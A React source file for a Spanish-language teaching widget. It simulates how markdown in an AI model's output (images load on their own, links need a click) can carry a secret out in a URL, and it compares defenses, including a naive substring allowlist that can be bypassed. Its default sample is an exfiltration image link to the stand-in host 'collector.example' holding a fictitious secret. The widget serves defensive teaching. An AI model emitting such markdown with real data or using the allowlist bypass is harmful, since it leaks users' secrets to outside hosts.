import ExfilSandboxEnglish from './ExfilSandbox.english';
import { useWidgetLocale } from '@/widgets/kit/locale';
import type { Locale } from '@/lib/i18n';
import { useMemo, useState, type CSSProperties } from 'react';
import { Widget, Segmented, Readout, Callout } from '@/widgets/kit';
import { ALLOWED, DEFENSES, SECRET, leaked, parseUrl, requestsMade, samples, type DefenseId } from './lib';

/**
 * Banco de pruebas de canales de exfiltración (inocuo: dominio .example reservado y secreto ficticio).
 * Pregunta: ¿qué peticiones de red provoca una salida del asistente y qué defensa las corta de verdad?
 * El lector elige una salida o escribe la suya, aplica una defensa y ve las peticiones resultantes con una marca
 * cuando el secreto viaja en la URL. La tabla inferior cuenta, para cada defensa, cuántas de las siete salidas
 * maliciosas siguen filtrando el secreto sin clic (imágenes) o con clic (enlaces).
 * Datos: plantillas generadas por la misma celda de Pyodide de la lección; no son mediciones.
 */

const CUSTOM = 'custom';
type Leak = 'zero' | 'click' | 'safe' | 'lost';
const SHORT: Record<DefenseId, string> = { none: 'Ninguna', noimg: 'Sin img.', naive: 'Ingenua', host: 'Por host' };
const LEAK_BG: Record<Leak, string> = {
  zero: 'color-mix(in srgb, var(--viz-8) 30%, transparent)',
  click: 'color-mix(in srgb, var(--viz-4) 30%, transparent)',
  safe: 'color-mix(in srgb, var(--viz-3) 14%, transparent)',
  lost: 'color-mix(in srgb, var(--ink-3) 18%, transparent)',
};
const LEAK_TXT: Record<Leak, string> = { zero: 'sin clic', click: 'con clic', safe: 'no sale', lost: 'se pierde' };

function Row({ r, sel, defense, onPick }: { r: { id: string; name: string; cells: Leak[] }; sel: boolean; defense: DefenseId; onPick: (id: string, d: DefenseId) => void }) {
  return (
    <>
      <button type="button" onClick={() => onPick(r.id, defense)} style={{ minWidth: 0, textAlign: 'left', border: 'none', background: sel ? 'color-mix(in srgb, var(--viz-1) 18%, transparent)' : 'transparent', color: 'var(--ink)', fontWeight: sel ? 600 : 400, fontSize: '0.76rem', padding: '0.2rem 0.3rem', borderRadius: 4, cursor: 'pointer', overflowWrap: 'anywhere' }}>{r.name}</button>
      {r.cells.map((c, j) => {
        const d = DEFENSES[j].id;
        const on = sel && d === defense;
        return (
          <button key={d} type="button" aria-label={`${r.name}, ${DEFENSES[j].label}: ${LEAK_TXT[c]}`} onClick={() => onPick(r.id, d)} style={{ minWidth: 0, border: on ? '2px solid var(--ink)' : '1px solid var(--line)', background: LEAK_BG[c], color: 'var(--ink)', borderRadius: 4, fontSize: '0.68rem', padding: '0.15rem 0.1rem', cursor: 'pointer', lineHeight: 1.2 }}>
            {LEAK_TXT[c]}
          </button>
        );
      })}
    </>
  );
}

function ExfilSandboxSpanish() {
  const all = useMemo(() => samples(), []);
  const [sel, setSel] = useState<string>('img-query');
  const [defense, setDefense] = useState<DefenseId>('none');
  const [custom, setCustom] = useState('Mira: ![x](https://collector.example/p?d=COBRE-731)');

  const fn = DEFENSES.find((d) => d.id === defense)!.fn;
  const md = sel === CUSTOM ? custom : all.find((s) => s.id === sel)!.md;
  const after = fn(md);
  const before = requestsMade(md);
  const reqs = requestsMade(after);

  /* matriz: para cada salida y cada defensa, ¿qué canal sigue sacando el secreto? */
  const matrix = useMemo(() => {
    const bad = all.filter((s) => requestsMade(s.md).some((r) => leaked(r.url)));
    const cell = (md: string, fn: (m: string) => string): Leak => {
      const rs = requestsMade(fn(md)).filter((r) => leaked(r.url));
      if (rs.some((r) => r.kind === 'imagen')) return 'zero';
      if (rs.some((r) => r.kind === 'enlace')) return 'click';
      // una salida legítima cuya petición desaparece: la defensa cuesta utilidad
      return requestsMade(md).length > requestsMade(fn(md)).length && !requestsMade(md).some((r) => leaked(r.url)) ? 'lost' : 'safe';
    };
    return {
      total: bad.length,
      rows: all.map((s) => ({ id: s.id, name: s.name, cells: DEFENSES.map((d) => cell(s.md, d.fn)) })),
      zero: DEFENSES.map((d) => bad.filter((s) => cell(s.md, d.fn) === 'zero').length),
      click: DEFENSES.map((d) => bad.filter((s) => cell(s.md, d.fn) === 'click').length),
    };
  }, [all]);

  const leakZero = reqs.filter((r) => r.kind === 'imagen' && leaked(r.url)).length;
  const leakClick = reqs.filter((r) => r.kind === 'enlace' && leaked(r.url)).length;

  const reset = () => {
    setSel('img-query');
    setDefense('none');
  };

  const box: CSSProperties = {
    border: '1px solid var(--line)',
    borderRadius: 'var(--r-md)',
    background: 'var(--viz-surface)',
    padding: '0.6rem 0.75rem',
    minWidth: 0,
  };
  const code: CSSProperties = {
    fontFamily: 'var(--font-mono)',
    fontSize: '0.78rem',
    lineHeight: 1.5,
    color: 'var(--ink)',
    whiteSpace: 'pre-wrap',
    overflowWrap: 'anywhere',
    margin: 0,
  };
  const cap: CSSProperties = { fontSize: '0.72rem', color: 'var(--ink-2)', textTransform: 'uppercase', letterSpacing: '0.04em', marginBottom: '0.3rem' };

  return (
    <Widget
      layout="bottom"
      onReset={reset}
      hint="Pulsa una casilla de la matriz para ver esa salida con esa defensa. Las imágenes se piden solas al mostrar el texto; los enlaces, solo con un clic. Prueba las dos listas blancas con las salidas «host permitido como parámetro» y «dominio permitido como prefijo»."
      controls={
        <>
          <Segmented
            label="Defensa"
            value={defense}
            onChange={setDefense}
            options={DEFENSES.map((d) => ({ value: d.id, label: d.label }))}
          />
        </>
      }
      readouts={
        <>
          <Readout label="Peticiones antes" value={String(before.length)} />
          <Readout label="Peticiones después" value={String(reqs.length)} />
          <Readout label="Con secreto, sin clic" value={String(leakZero)} emphasis={leakZero > 0} color={leakZero > 0 ? 'var(--viz-8)' : undefined} />
          <Readout label="Con secreto, con clic" value={String(leakClick)} emphasis={leakClick > 0} color={leakClick > 0 ? 'var(--viz-8)' : undefined} />
        </>
      }
    >
      <div style={{ display: 'grid', gap: '0.75rem', padding: '0.75rem', color: 'var(--ink)' }}>
        <div style={box}>
          <div style={cap}>Cada salida con cada defensa: ¿sale el secreto? (pulsa una casilla)</div>
          <div role="table" style={{ display: 'grid', gridTemplateColumns: 'minmax(0, 1.6fr) repeat(4, minmax(0, 1fr))', gap: 3, fontSize: '0.76rem', alignItems: 'stretch' }}>
            <div role="columnheader" />
            {DEFENSES.map((d) => (
              <button key={d.id} type="button" onClick={() => setDefense(d.id)} style={{ minWidth: 0, border: 'none', background: d.id === defense ? 'color-mix(in srgb, var(--viz-1) 18%, transparent)' : 'transparent', color: 'var(--ink)', fontWeight: 600, fontSize: '0.7rem', padding: '0.2rem 0.1rem', borderRadius: 4, cursor: 'pointer', overflowWrap: 'normal', lineHeight: 1.2 }}>{SHORT[d.id]}</button>
            ))}
            {matrix.rows.map((r) => (
              <Row key={r.id} r={r} sel={sel === r.id} defense={defense} onPick={(id, d) => { setSel(id); setDefense(d); }} />
            ))}
            <div style={{ fontWeight: 600, padding: '0.2rem 0.3rem', borderTop: '1px solid var(--line)' }}>Filtran, de {matrix.total}</div>
            {DEFENSES.map((d, j) => (
              <div key={d.id} style={{ textAlign: 'center', padding: '0.2rem 0.1rem', borderTop: '1px solid var(--line)', fontVariantNumeric: 'tabular-nums' }}>
                {matrix.zero[j]} + {matrix.click[j]}
              </div>
            ))}
          </div>
          <div style={{ display: 'flex', flexWrap: 'wrap', gap: '0.3rem 0.9rem', marginTop: '0.45rem', fontSize: '0.74rem', color: 'var(--ink-2)', alignItems: 'center' }}>
            {(['zero', 'click', 'safe', 'lost'] as Leak[]).map((k) => (
              <span key={k} style={{ display: 'inline-flex', gap: 4, alignItems: 'center' }}>
                <span style={{ width: 12, height: 12, borderRadius: 3, background: LEAK_BG[k], border: '1px solid var(--line)' }} />
                {k === 'zero' ? 'sale sin clic (imagen)' : k === 'click' ? 'sale si alguien pulsa (enlace)' : k === 'safe' ? 'no sale' : 'la imagen legítima se pierde'}
              </span>
            ))}
            <span>Fila de totales: sin clic + con clic.</span>
            <button type="button" onClick={() => setSel(CUSTOM)} style={{ border: '1px solid var(--line-strong)', background: sel === CUSTOM ? 'color-mix(in srgb, var(--viz-1) 18%, transparent)' : 'var(--viz-surface)', color: 'var(--ink)', borderRadius: 4, padding: '0.1rem 0.45rem', cursor: 'pointer', fontSize: '0.74rem' }}>Escribir la mía</button>
          </div>
        </div>

        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(min(100%, 16rem), 1fr))', gap: '0.75rem' }}>
          <div style={box}>
            <div style={cap}>Texto que produce el asistente</div>
            {sel === CUSTOM ? (
              <textarea
                value={custom}
                onChange={(e) => setCustom(e.target.value)}
                rows={4}
                aria-label="Salida propia"
                style={{ ...code, width: '100%', background: 'transparent', border: '1px solid var(--line)', borderRadius: 'var(--r-sm)', padding: '0.3rem', resize: 'vertical' }}
              />
            ) : (
              <pre style={code}>{md}</pre>
            )}
          </div>
          <div style={box}>
            <div style={cap}>Lo que llega al navegador tras la defensa</div>
            <pre style={code}>{after || '(vacío)'}</pre>
          </div>
        </div>

        <div style={box}>
          <div style={cap}>Peticiones de red que dispara</div>
          {reqs.length === 0 ? (
            <div style={{ fontSize: '0.85rem', color: 'var(--ink-2)' }}>Ninguna: no hay nada que el navegador pida.</div>
          ) : (
            <ul style={{ listStyle: 'none', margin: 0, padding: 0, display: 'grid', gap: '0.35rem' }}>
              {reqs.map((r, i) => {
                const p = parseUrl(r.url);
                const lk = leaked(r.url);
                const allowed = ALLOWED.includes(p.host);
                return (
                  <li key={i} style={{ display: 'flex', flexWrap: 'wrap', gap: '0.4rem', alignItems: 'baseline', fontSize: '0.82rem' }}>
                    <span style={{ fontWeight: 600 }}>{r.kind === 'imagen' ? 'Imagen (automática)' : 'Enlace (con clic)'}</span>
                    <code style={{ fontFamily: 'var(--font-mono)', fontSize: '0.76rem', overflowWrap: 'anywhere', minWidth: 0 }}>{r.url}</code>
                    <span style={{ color: 'var(--ink-2)' }}>host: {p.host || '(propio origen)'}{allowed ? ' (permitido)' : ''}</span>
                    {lk && (
                      <span style={{ color: 'var(--ink)', background: 'color-mix(in srgb, var(--viz-8) 22%, transparent)', borderRadius: 4, padding: '0 0.35rem', fontWeight: 600 }}>
                        el secreto {SECRET} viaja en la URL
                      </span>
                    )}
                  </li>
                );
              })}
            </ul>
          )}
        </div>

        {defense === 'naive' && (
          <Callout tone="warn">La subcadena «docs.example» aparece en la URL aunque el host sea otro. Quien comprueba con <code>in</code> en lugar de analizar la URL deja pasar a <code>collector.example</code>.</Callout>
        )}
        {defense === 'noimg' && (
          <Callout tone="info">Sin imágenes remotas no hay canal sin clic, pero un enlace con el secreto sigue ahí: hace falta que alguien lo pulse.</Callout>
        )}
        {defense === 'host' && (
          <Callout tone="good">Con el host analizado y comparado exactamente, ninguna de las {matrix.total} salidas maliciosas saca el secreto. Sigue existiendo el canal que no es de renderizado (herramientas, correos): esta defensa no lo ve.</Callout>
        )}
      </div>
    </Widget>
  );
}


export default function ExfilSandbox({ locale }: { locale?: Locale } = {}) {
  const language = useWidgetLocale(locale);
  return language === 'en' ? <ExfilSandboxEnglish /> : <ExfilSandboxSpanish />;
}
